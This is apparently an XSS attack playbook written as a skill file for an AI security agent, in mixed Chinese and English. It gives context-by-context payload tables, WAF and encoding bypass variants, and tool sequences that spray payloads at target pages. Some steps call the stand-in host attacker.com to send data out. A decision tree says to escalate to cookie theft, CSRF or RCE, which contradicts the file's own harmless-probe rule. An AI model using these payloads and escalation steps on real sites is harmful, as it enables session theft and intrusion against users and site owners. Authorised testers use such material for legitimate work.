---
name: xss-cross-site-scripting
description: >-
  XSS playbook. Use when user-controlled content reaches HTML, attributes, JavaScript, DOM sinks, uploads, or multi-context rendering paths.
---

> **P3-CORE-SPLIT**：本 playbook 已拆分为薄核心 + 参考文件。完整 XSS 载荷目录（多反射/高级向量/CSP 绕过/过滤&WAF 绕过/二阶/Blind/利用链 §2–§8）见 `references/xss-cross-site-scripting_details.md`；本文件只保留**可执行核心**（网页流适配 · 速查 · 路由 · 注入上下文矩阵 · 决策树 · ZSEANO 方法 · 测试清单）。具体载荷/命令/利用步骤按需 Read 该参考文件。

> **网页流执行适配（落实 sec-workflow §0.1 铁律 #2 · 强制）**：完整约束见 `sec-workflow/references/playbook_contract.md` §网页流适配（secbrowser 唯一底座、RPC 单一真相源 `secbrowser-agent/references/api.md`、禁止手拼重放）。


> **本类 secbrowser 验证思路**：按下述 ①–⑦ 步执行（secbrowser 唯一执行底座）。
> ① **怎么想（思路来源）**：2026 年的重心已从"反射型"转向 **DOM 型 + 存储型 + 客户端渲染**——因为服务端已经把输出编码做在模板里，XSS 改由**前端把数据插进 DOM 的那一刻**决定。入口要专门去找那些"从 URL 参数 / postMessage / localStorage / JSON 响应 / WebSocket 消息 / 富文本 / Markdown 渲染器 里取值后写进 DOM"的位置。`javascript:`、`data:`、`vbscript:` 这类伪协议在**新窗口/表单跳转**场景（`window.open`、`location.href`、表单 action）仍可用，即使 innerHTML 过滤掉了。
>
> ② **怎么构造（变形清单）**：
> - 事件属性探针：`<img src=x onerror=ZZQ7()>`（最通用）· `<svg onload=ZZQ7()>` · `<body onload=...>` · `<details open ontoggle=...>`（绕过严格 CSP 的白名单标签）
> - 免属性触发：`<script src=//外链>`（需外连，慎用）· `<iframe srcdoc="<script>...">` · `<object data=...>` · `<embed>`
> - 伪协议：`javascript:ZZQ7()` · `data:text/html,<script>...`（在 `location`/`open` 场景）
> - 编码绕过：HTML 实体 `&#x6a;` · 十进制/十六进制实体 · 百分号编码（URL 参数场景）· `<`（JS 字符串场景）· 混合大小写 `oNeRrOr` · 标签内插 `<scr<script>ipt>`
> - **DOM 型专用**（这是找 sink 的关键）：`location.hash` / `location.search` / `document.referrer` / `localStorage` / `postMessage` 的 `event.data` / JSON 字段 / `document.URL` 片段
> - 无害探针原则：**只弹无害标记**（`ZZQ7MARKER` 或读 `document.domain`），**不读 cookie**（HttpOnly 读不到且易被当窃密）、不外连
>
> ③ **怎么判成功/失败信号**：
> - 唯一可靠信号：**在受控页面观察到无害标记被执行**（`browser.eval` 读取已定义的全局标记，或看 `browser.getDom` 出现的副作用节点）
> - 反射型：注入后**在浏览器里**看是否执行（不是看响应体里有没有回显——回显 ≠ 执行）
> - DOM 型：代码审计/搜索 sink 找到赋值链 + 在浏览器 console 验证 sink 被写入
> - 失败信号：全部 payload 都被原样显示在文本位置 → 说明编码有效；WAF 拦截错误页一致 → 换变形；CSP 挡住 inline → 换触发方式（别去绕 CSP，先看有没有白名单域）
> - `match` 预过滤：只看响应体是否**反射**了探针（`match` 找 `ZZQ7` 出现位置）能快速区分"被反射"与"被拦截"
>
> ④ **失败换哪个维度**：① **换 sink**（找别的写入点：属性赋值、`innerHTML`、`eval`、模板 `{{}}`、框架 `v-html`/`dangerouslySetInnerHTML`）② 换编码层 ③ 换上下文（HTML 正文 vs 属性 vs JS 字符串 vs URL 上下文 —— 决定用哪族 payload）④ 换载体（URL 参数 vs 表单 vs JSON vs 存储后由他人触发）⑤ 换判定手段（无法观测执行时，用 CSP 报告/无害标记 + 截图证据）
>
> ⑤ **具体 RPC 序列**：
> ```
> # 1) 找反射点（先看哪些参数会被回显）
> repeater.send {"request":{"method":"GET","url":"<页面?param=ZZQ7>"},"match":"ZZQ7","matchContext":2}
> # 2) 变形字典批量找有效载荷
> intruder.run {"target":{"url":"<页面?param=§>"},"payloads":["<img src=x onerror=ZZQ7()>","<svg onload=ZZQ7()>","<details open ontoggle=ZZQ7()>","javascript:ZZQ7()",""><img src=x onerror=ZZQ7()>","<img src=x onerror=ZZQ7()>"],"mode":"sniper","onlyAnomalies":true}
> # 3) 真实浏览器验证是否执行（反射型核心步骤）
> browser.navigateAndCapture {"url":"<页面?param=<载荷>>","waitMs":1500}
> browser.eval {"expression":"typeof ZZQ7 !== 'undefined'"}          # DOM 型反射的判定
> # 4) DOM 型：先看表单/存储结构，再定位 sink
> agent.reconSummary {"includeForms":true,"includeStorage":true}   # storageKeys + form 结构
> browser.eval {"expression":"JSON.stringify(Object.keys(localStorage))"}
> source.search {"pattern":"(innerHTML|outerHTML|eval|document\.write|insertAdjacentHTML|dangerouslySetInnerHTML|v-html)"}
> # 5) postMessage 场景
> browser.eval {"expression":"window.addEventListener('message',e=>{document.title=e.data})"}   # 无害标记
> # 6) 存储型：提交后换一个"受害者视角"的干净会话观察
> session.save {"label":"victim"}
> browser.navigateAndCapture {"url":"<查看页>","waitMs":1500}
> ```
>
> ⑥ **判定的硬门槛**：必须在**真实浏览器里观测到探针被执行**（`browser.eval` 判定或副作用截图）。响应体出现 payload 字符串**只是反射，不构成漏洞**——这是 XSS 报告最常见的误报。
>
> ⑦ **红线**：**只做无害证明**——弹无害标记 / 读 `document.domain`，**不读 cookie（尤其 HttpOnly 本就读不到）· 不读 localStorage 真实令牌 · 不外连上报域名 · 不写任何文件**；不投毒他人页面、不做钓鱼页；不利用 XSS 提权或横向。


**执行契约（照 sec-workflow 执行）**：完整执行契约见 `sec-workflow/references/playbook_contract.md` §执行契约（载荷原样使用、落库前对照 checklist·CWE·OWASP·评级、对齐 `sec-report` §1.1）。

### 速查（基于原文）
- **触发关键词**：HTML 注入、属性/JS 上下文、DOM sink、上传与多上下文渲染
- **核心检测**：基础探针 `<svg onload=alert(1)>` / `<img src=1 onerror=alert(1)>`（完整载荷目录见 `references/xss-cross-site-scripting_details.md`）
- **验证要点**：
  - 先识别注入上下文（HTML / JS / 属性 / URL）再选 payload
  - 测试非恶意标签（`<h2>`、`<img>`、`<table>`）是否原样反射
  - 检查过滤逻辑：编码、大小写变异、碎片化
  - 检查参数名是否被反射（WAF 盲区）
  - 反射不存在时测 blind XSS（联系表单、UA、注册字段）

# SKILL: Cross-Site Scripting (XSS) — Expert Attack Playbook

> **AI LOAD INSTRUCTION**: This skill covers non-obvious XSS techniques, context-specific payload selection, WAF bypass, CSP bypass, and post-exploitation. Assume the reader already knows `<script>alert(1)</script>` — this file only covers what base models typically miss. For real-world CVE cases, HttpOnly bypass strategies, XS-Leaks side channels, and session fixation attacks, load the companion [SCENARIOS.md](./SCENARIOS.md).

## 0. RELATED ROUTING

### Extended Scenarios

Also load [SCENARIOS.md](./SCENARIOS.md) when you need:
- Django debug page XSS (CVE-2017-12794) — duplicate key error → unescaped exception → XSS
- UTF-7 XSS for legacy IE environments (`+ADw-script+AD4-`)
- HttpOnly bypass methodology — proxy-the-browser, session riding, CSRF-via-XSS
- XS-Leaks side channel attacks — timing oracle, cache probing, `performance.now()` measurement
- Session fixation via XSS — pre-set session ID before victim login
- DOM clobbering techniques for CSP-restricted environments

Before broad payload spraying, you can first load:

- [upload insecure files](../upload-insecure-files/SKILL.md) when you need the full upload path: validation, storage, preview, and sharing behavior

### Quick context picks

| Context | First Pick | Backup |
|---|---|---|
| HTML body | `<svg onload=alert(1)>` | `<img src=1 onerror=alert(1)>` |
| Quoted attribute | `" autofocus onfocus=alert(1)//` | `" onmouseover=alert(1)//` |
| JavaScript string | `'-alert(1)-'` | `'</script><svg onload=alert(1)>` |
| URL / href sink | `javascript:alert(1)` | `data:text/html,<svg onload=alert(1)>` |
| Tag body like `title` | `</title><svg onload=alert(1)>` | `</textarea><svg onload=alert(1)>` |
| SVG / XML sink | `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>` | XHTML namespace payload |

> 上述各上下文的完整载荷块见 `references/xss-cross-site-scripting_details.md`（需要时显式 Read）。

---

## 1. INJECTION CONTEXT MATRIX

Identify context **before** picking a payload. Wrong context = wasted attempts.

| Context | Indicator | Opener | Payload |
|---|---|---|---|
| HTML outside tag | `<b>INPUT</b>` | `<svg onload=` | `<svg onload=alert(1)>` |
| HTML attribute value | `value="INPUT"` | `"` close attr | `"onmouseover=alert(1)//` |
| Inline attr, no tag close | Quoted, `>` stripped | Event injection | `"autofocus onfocus=alert(1)//` |
| Block tag (title/script/textarea) | `<title>INPUT</title>` | Close tag first | `</title><svg onload=alert(1)>` |
| href / src / data / action | link or form | Protocol | `javascript:alert(1)` |
| JS string (single quote) | `var x='INPUT'` | Break string | `'-alert(1)-'` or `'-alert(1)//` |
| JS string with escape | Backslash escaping | Double escape | `\'-alert(1)//` |
| JS logical block | Inside if/function | Close + inject | `'}alert(1);{'` |
| JS anywhere on page | `<script>...INPUT` | Break script | `</script><svg onload=alert(1)>` |
| XML page (`text/xml`) | XML content-type | XML namespace | `<x:script xmlns:x="http://www.w3.org/1999/xhtml">alert(1)</x:script>` |

---

## 2–8. 利用节（载荷目录）

- **§2 MULTI-REFLECTION ATTACKS** — 双/三反射、双输入联合触发
- **§3 ADVANCED INJECTION VECTORS** — DOM 插入、PHP_SELF、上传 XSS、postMessage、XML-Based、无闭合标签
- **§4 CSP BYPASS TECHNIQUES** — JSONP / AngularJS CDN / Angular 表达式 / base-uri / Dangling Markup
- **§5 FILTER AND WAF BYPASS** — 参数名攻击、编码链、标签变形、碎片化、无事件处理器向量
- **§6 SECOND-ORDER XSS** — 存储后再渲染，绕过即时编码
- **§7 BLIND XSS METHODOLOGY** — 回调载荷与最小收集器
- **§8 XSS EXPLOITATION CHAIN** — 窃 cookie / Keylogger / CSRF-via-XSS / WordPress→RCE / 浏览器远控（仅授权实验室）

> 上述 §2–§8 全部载荷与利用链代码见 `references/xss-cross-site-scripting_details.md`（需要时显式 Read）。

---

## 9. DECISION TREE

```
Test XSS entry point
├── Input reflected in response?
│   ├── YES → Identify context (HTML / JS / attr / URL)
│   │         → Select context-appropriate payload
│   │         → If blocked → check filter behavior
│   │         │   → Try encoding, case mutation, fragmentation
│   │         │   → Check if parameter NAME is reflected (WAF gap)
│   │         └── Success → escalate (cookie steal / CSRF / RCE)
│   └── NO  → Is it stored? → Inject blind XSS payload
│             Is it in DOM? → Check JS source for unsafe sinks
│                             (innerHTML, eval, document.write, location.href)
└── CSP present?
    ├── Check for JSONP endpoints on allow-listed domains
    ├── Check for AngularJS on CDN allow-list
    ├── Check for base-uri missing → <base> injection
    └── Check for unsafe-eval or unsafe-inline exceptions
```

---

## 10. XSS TESTING PROCESS (ZSEANO METHOD)

1. **Step 1** — Test non-malicious tags: `<h2>`, `<img>`, `<table>` — are they reflected raw?
2. **Step 2** — Test incomplete tags: `<iframe src=//attacker.com/c=` (no closing `>`) 
3. **Step 3** — Encoding probes: `<%00h2`, `%0d`, `%0a`, `%09`, `%253C`  
4. **Step 4** — If filtering `<script>` and `onerror` but NOT `<script ` (without close): `<script src=//attacker.com?c=`
5. **Step 5** — Blacklist check: does `<svg>` work? Does `<ScRiPt>` work?
6. Note: **the same filter likely exists elsewhere** — if they filter `<script>` in search, do they filter it in file upload filename? In profile bio?

**Key insight**: Filter presence = vulnerability exists, developer tried to patch. Chase that thread across the entire application.

---

> 具体载荷/命令/利用步骤见 `references/xss-cross-site-scripting_details.md`（需要时显式 Read）。
